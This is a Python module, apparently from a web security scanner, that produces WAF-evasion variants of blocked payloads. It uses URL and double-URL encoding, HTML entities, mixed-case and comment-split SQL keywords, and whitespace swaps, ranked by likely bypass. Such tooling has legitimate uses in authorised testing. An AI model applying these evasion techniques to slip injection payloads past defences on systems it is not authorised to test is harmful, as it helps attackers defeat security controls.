"""WAF-evasion payload mutations.

A small, dependency-free encoding/obfuscation engine used when a *plain* payload is rejected by a
WAF/block page. `mutate()` returns transformed variants of a payload, ordered most-likely-to-bypass
first, so the caller can retry a blocked probe with `%27` / `%2527` / `&#x27;` / mixed-case / comment
forms instead of giving up (the "WAF evasion defined but never applied" gap).

Every function is pure and total (never raises); unknown input just yields fewer variants.
"""
from __future__ import annotations

import re
import urllib.parse as _url

_SQL_KEYWORDS = re.compile(
    r"\b(union|select|from|where|and|or|order|by|group|having|insert|update|delete|drop|"
    r"sleep|benchmark|waitfor|delay|concat|substring|substr|char|ascii|information_schema)\b",
    re.IGNORECASE)


def _url_encode(s: str) -> str:
    return _url.quote(s, safe="")


def _double_url_encode(s: str) -> str:
    return _url.quote(_url.quote(s, safe=""), safe="")


def _hex_entities(s: str) -> str:
    return "".join(f"&#x{ord(c):x};" for c in s)


def _dec_entities(s: str) -> str:
    return "".join(f"&#{ord(c)};" for c in s)


def _unicode_escape(s: str) -> str:
    return "".join((f"\\u{ord(c):04x}" if not c.isalnum() else c) for c in s)


def _mixed_case(s: str) -> str:
    # Flip the case of SQL keywords (WHERE -> WhErE) — classic keyword-filter bypass.
    def _flip(m):
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group(0)))
    return _SQL_KEYWORDS.sub(_flip, s)


def _inline_comment(s: str) -> str:
    # Replace spaces with /**/ and break up keywords (SELECT -> SEL/**/ECT) — MySQL-style evasion.
    out = s.replace(" ", "/**/")
    return _SQL_KEYWORDS.sub(lambda m: m.group(0)[:2] + "/**/" + m.group(0)[2:], out)


def _plus_for_space(s: str) -> str:
    return s.replace(" ", "+")


def _tab_for_space(s: str) -> str:
    return s.replace(" ", "\t")


# Ordered by empirical bypass likelihood (cheap encodings first).
_TECHNIQUES = (
    ("url", _url_encode),
    ("double_url", _double_url_encode),
    ("hex_entity", _hex_entities),
    ("dec_entity", _dec_entities),
    ("mixed_case", _mixed_case),
    ("inline_comment", _inline_comment),
    ("tab_space", _tab_for_space),
    ("plus_space", _plus_for_space),
    ("unicode", _unicode_escape),
)


def mutate(payload: str, max_variants: int = 8) -> list[str]:
    """Return WAF-evasion variants of `payload`, deduped, original excluded, capped at `max_variants`
    (most-likely-to-bypass first). Empty input -> []."""
    if not payload:
        return []
    out: list[str] = []
    seen = {payload}
    for _name, fn in _TECHNIQUES:
        try:
            v = fn(payload)
        except Exception:
            continue
        if v and v not in seen:
            seen.add(v)
            out.append(v)
        if len(out) >= max_variants:
            break
    return out


def mutations_with_names(payload: str, max_variants: int = 8) -> list[tuple]:
    """Like mutate() but returns (technique_name, variant) pairs — for logging which encoding bypassed."""
    if not payload:
        return []
    out: list = []
    seen = {payload}
    for name, fn in _TECHNIQUES:
        try:
            v = fn(payload)
        except Exception:
            continue
        if v and v not in seen:
            seen.add(v)
            out.append((name, v))
        if len(out) >= max_variants:
            break
    return out
